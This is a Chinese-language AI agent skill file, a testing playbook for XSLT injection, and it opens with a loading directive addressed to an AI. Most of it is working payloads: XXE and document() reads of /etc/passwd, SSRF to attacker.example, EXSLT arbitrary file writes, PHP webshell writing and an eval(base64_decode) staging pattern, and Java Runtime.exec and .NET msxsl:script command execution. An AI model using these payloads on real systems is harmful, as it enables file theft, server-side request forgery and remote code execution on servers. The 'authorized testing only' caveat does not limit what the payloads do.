---
name: xslt-injection
description: >-
  XSLT 注入测试：处理器指纹识别、XXE 与 document() SSRF、EXSLT 写入原语、PHP/Java/.NET 扩展 RCE 面。当用户可控的 XSLT/样式表输入或转换端点处于范围内时使用。
---

# SKILL：XSLT 注入 — 测试手册

> **AI 加载指令**：当**受攻击者影响的 XSLT** 在服务端被编译/执行时，即发生 XSLT 注入。先确定**处理器家族**（Java/.NET/PHP/libxslt）。然后按平台串联 **document()**、**外部实体**、**EXSLT** 或**内嵌脚本/扩展函数**。**仅限授权测试**；许多 payload 具有破坏性。路由说明：如果输入只是通用 XML 解析且可能不会流经 XSLT，请交叉加载 `xxe-xml-external-entity`；如果关注出站 `document(http:...)` 请求，请交叉加载 `ssrf-server-side-request-forgery`。

---

## 0. 快速开始

1. **寻找危险点**：名为 `xslt`、`stylesheet`、`transform`、`template` 的参数、SOAP 样式表、报表生成器、XML→HTML 转换器。
2. **探测回显**：注入唯一的命名空间或 `xsl:value-of select="'marker'"` — 如果输出发生变化，很可能发生了执行。
3. **指纹识别** 处理器（§1）。
4. 按家族**升级**：**document()** / **XXE**（§2–3）、**EXSLT 写入**（§4）、**PHP**（§5）、**Java**（§6）、**.NET**（§7）。

**快速探针**（无害标记）：

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:value-of select="'XSLT_PROBE_OK'"/>
  </xsl:template>
</xsl:stylesheet>
```

---

## 1. 厂商识别

在表达式中使用标准的 **system-property** 读取：

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text"/>
  <xsl:template match="/">
    <xsl:text>vendor=</xsl:text><xsl:value-of select="system-property('xsl:vendor')"/>
    <xsl:text>&#10;version=</xsl:text><xsl:value-of select="system-property('xsl:version')"/>
    <xsl:text>&#10;vendor-url=</xsl:text><xsl:value-of select="system-property('xsl:vendor-url')"/>
  </xsl:template>
</xsl:stylesheet>
```

**典型指纹**（示例，非穷尽）：

| 信号 | 可能的引擎 |
|--------|------------------|
| `Apache Software Foundation` / Xalan 标记 | Xalan (Java) |
| `Saxonica` / Saxon URI 线索 | Saxon |
| `libxslt` / GNOME 栈 | libxslt (C，常通过 PHP、nginx 模块等使用) |
| Microsoft URL / MSXML 字符串 | MSXML / .NET XSLT 栈 |

根据结果选择 §5–§7 的路径。

---

## 2. 外部实体（通过 XSLT 的 XXE）

当解析器允许 DTD 时，XSLT 1.0 允许在样式表或源中使用**基于 DTD 的实体**：

```xml
<!DOCTYPE xsl:stylesheet [
  <!ENTITY ext_file SYSTEM "file:///etc/passwd">
]>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text"/>
  <xsl:template match="/">
    <xsl:value-of select="'ENTITY_START'"/>
    <xsl:value-of select="&ext_file;"/>
    <xsl:value-of select="'ENTITY_END'"/>
  </xsl:template>
</xsl:stylesheet>
```

**注意**：加固过的解析器会禁用外部 DTD — 此处失败并不能排除其他 XSLT 向量（见 §3）。

---

## 3. 通过 `document()` 读取文件

`document()` 会将另一个 XML 文档加载为节点集；本地文件通常会被当作 XML 解析（输出嘈杂），但**错误信息和部分读取**仍可能泄露内容。

**Unix 示例**：

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:output method="text"/>
  <xsl:template match="/">
    <xsl:copy-of select="document('/etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```

**Windows 示例**：

```xml
<xsl:copy-of select="document('file:///c:/windows/win.ini')"/>
```

**SSRF / 带外**：

```xml
<xsl:copy-of select="document('http://attacker.example/ssrf')"/>
```

如果内联数据没有返回给客户端，可结合**基于报错**或**基于时间**的观察方式。

---

## 4. 通过 EXSLT 写入文件（`exslt:document`）

当启用 **EXSLT common** 扩展时：

```xml
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:exploit="http://exslt.org/common"
  extension-element-prefixes="exploit">
  <xsl:template match="/">
    <exploit:document href="/tmp/evil.txt" method="text">
      <xsl:text>PROOF_CONTENT</xsl:text>
    </exploit:document>
  </xsl:template>
</xsl:stylesheet>
```

**影响**：在路径权限允许的位置任意写文件 — 常可通过 webroot、cron 路径或包含点转化为 **RCE**。

---

## 5. 通过 PHP 实现 RCE（`php:function`）

需要 PHP XSLT 以 **`registerPHPFunctions()`** 风格暴露（应用配置错误）。命名空间：

```xml
<xsl:stylesheet version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:php="http://php.net/xsl">
  <xsl:output method="text"/>
  <xsl:template match="/">
    <xsl:value-of select="php:function('readfile','index.php')"/>
  </xsl:template>
</xsl:stylesheet>
```

**目录列举**：

```xml
<xsl:value-of select="php:function('scandir','.')"/>
```

**危险模式**（历史上的滥用方式 — 仅在实验环境中验证）：

- `php:function('assert', string($payload))` — 依赖环境，通常已弃用/移除；在旧应用中可与 `include`/`require` 串联。
- `php:function('file_put_contents','/var/www/shell.php','<?php ...')` — 当可调用函数被草率加入白名单时可**写入 webshell**。
- `preg_replace` 搭配 **`/e`** 修饰符（旧版 PHP）— 替换字符串会被**作为 PHP 求值**；metasploit 风格链通常会包裹一段 blob 的 **base64_decode**，以夹带 **meterpreter**（或其他）分阶段 payload。PHP 7+ 已移除；仅与非常古老的运行时相关。

**旧版 PHP 等价写法**（演示 `/e` + base64 模式 — 仅限实验环境）：

```php
preg_replace('/.*/e', 'eval(base64_decode("BASE64_PHP_HERE"));', '', 1);
```

仅当 `php:function` 向用户样式表暴露 `preg_replace` 时，该攻击面才经 XSLT 出现（少见但属严重配置错误）。

**测试提示**：现代 PHP 加固通常会**阻止**这些用法；未拿到 RCE 并不消除 **document()** / **XXE**。

---

## 6. 通过 Java 实现 RCE（SAXON / XALAN 扩展）

Java 引擎可能暴露映射到静态方法的**扩展函数**。示例见历史安全公告；确切语法取决于**版本与扩展绑定**。

**示意模式**（概念性 — 需按允许的扩展命名空间与 API 调整）：

```xml
<xsl:stylesheet version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime">
  <xsl:template match="/">
    <xsl:variable name="rtobject" select="rt:getRuntime()"/>
    <xsl:value-of select="rt:exec($rtobject,'/bin/sh -c id')"/>
  </xsl:template>
</xsl:stylesheet>
```

**Saxon 风格静态 Java 集成**（高度依赖配置）：

```text
Runtime:exec(Runtime:getRuntime(), 'cmd.exe /C ping 192.0.2.1')
```

将 `192.0.2.1` 替换为你的实验环境监听地址 / 文档保留 IP（RFC 5737 TEST-NET）。

**操作指导**：如果扩展被禁用（常见的安全默认配置），转而在其他地方做 **document()**、SSRF 或**反序列化** — 并非所有 XSLT 端点都开启扩展。

---

## 7. 通过 .NET 实现 RCE（`msxsl:script`）

当允许 Microsoft XSLT **脚本块**时：

```xml
<xsl:stylesheet version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:msxsl="urn:schemas-microsoft-com:xslt"
    extension-element-prefixes="msxsl">
  <msxsl:script language="C#" implements-prefix="user">
    <![CDATA[
    public string xexec() {
      System.Diagnostics.Process.Start("cmd.exe", "/c whoami");
      return "ok";
    }
    ]]>
  </msxsl:script>
  <xsl:template match="/">
    <xsl:value-of select="user:xexec()"/>
  </xsl:template>
</xsl:stylesheet>
```

**默认安全配置**通常会禁用脚本 — 请将其理解为**启用时**的行为。

---

## 8. 决策树

```text
                    User influences XSLT or XML transform?
                                    |
                                   NO --> stop (out of scope)
                                    |
                                   YES
                                    |
                    +---------------+---------------+
                    |                               |
             output reflects                       no reflection
             injected logic?                    try blind channels
                    |                               |
                    v                               v
            system-property()                 errors, OOB, timing
            fingerprint vendor                      |
                    |                               |
        +-----------+-----------+                   |
        |           |           |                   |
      libxslt     Java        .NET              document()
        |           |           |                   |
    document()   Saxon/Xalan  msxsl:script?      SSRF/file
    EXSLT write  extensions?      |                   |
        |           |           C# Process         EXSLT?
        v           v           v                   v
    file R/W     rt/exec      cmd.exe /c         map evidence
```

---

## Payloads All The Things (PAT) 说明

**PayloadsAllTheThings** 项目记录了许多注入类别；对于 **XSLT**，维护者说明**没有专门的持续维护工具**章节可与 SQLi/XSS 工具链相比 — 利用是**处理器和配置特定的**，主要依靠代理/手工 payload 和自定义脚本。尽可能使用与目标相同引擎/版本的**本地实验环境复现**，并为此预留时间。

---

## 工具（实用）

| 类别 | 示例 |
|----------|----------|
| 代理 / 手工 | Burp Suite、OWASP ZAP — 重放样式表 payload，观察响应与错误 |
| XML/XSLT 实验环境 | 在虚拟机中匹配**确切**的处理器（PHP libxslt、Java Saxon 版本、.NET framework） |
| 带外 | 用于 `document('http://…')` 的 Collaborator / 私有回调服务器 |

没有任何单一通用扫描器能替代对**版本特定**行为的验证。

---

## 相关

- **xxe-xml-external-entity** — DTD/实体加固、通用 XML 解析器（`../xxe-xml-external-entity/SKILL.md`）。
- **ssrf-server-side-request-forgery** — 当 `document(http:…)` 或实体 URL 触发服务端请求时（`../ssrf-server-side-request-forgery/SKILL.md`）。
